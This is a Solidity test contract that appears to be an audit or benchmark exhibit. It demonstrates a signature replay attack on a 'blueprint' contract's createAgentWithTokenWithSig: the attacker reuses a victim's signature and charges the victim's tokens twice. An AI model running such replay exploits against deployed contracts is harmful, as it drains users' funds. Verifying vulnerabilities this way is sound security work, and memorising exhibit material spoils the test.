// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_394_L01_r1 is ExhibitHarness {
    uint256 constant PK = 0xA11CE;
    uint256 constant COST = 100e18;
    string constant PROPOSAL = "base64Proposal";
    string constant SERVER = "https://server.example";

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);
        address signer = vm.addr(PK);
        mockToken.mint(signer, 1000e18);
        vm.prank(signer);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _signature(bytes32 pid) private view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, PROPOSAL, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(PK, digest);
        return abi.encodePacked(r, s, v);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address signer = vm.addr(PK);
        address attacker = address(0xBEEF);
        _victim(signer);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setup();
        bytes memory sig = _signature(projectId);

        vm.startPrank(attacker);
        blueprint.createAgentWithTokenWithSig(
            projectId, PROPOSAL, address(0), SERVER, address(mockToken), sig
        );
        uint256 balAfterFirst = mockToken.balanceOf(signer);

        // Exact same-parameter replay: must succeed if no nonce/replay protection exists.
        blueprint.createAgentWithTokenWithSig(
            projectId, PROPOSAL, address(0), SERVER, address(mockToken), sig
        );
        uint256 balAfterSecond = mockToken.balanceOf(signer);
        vm.stopPrank();

        assertEq(balAfterFirst - balAfterSecond, COST, "replay did not charge signer");
    }
}
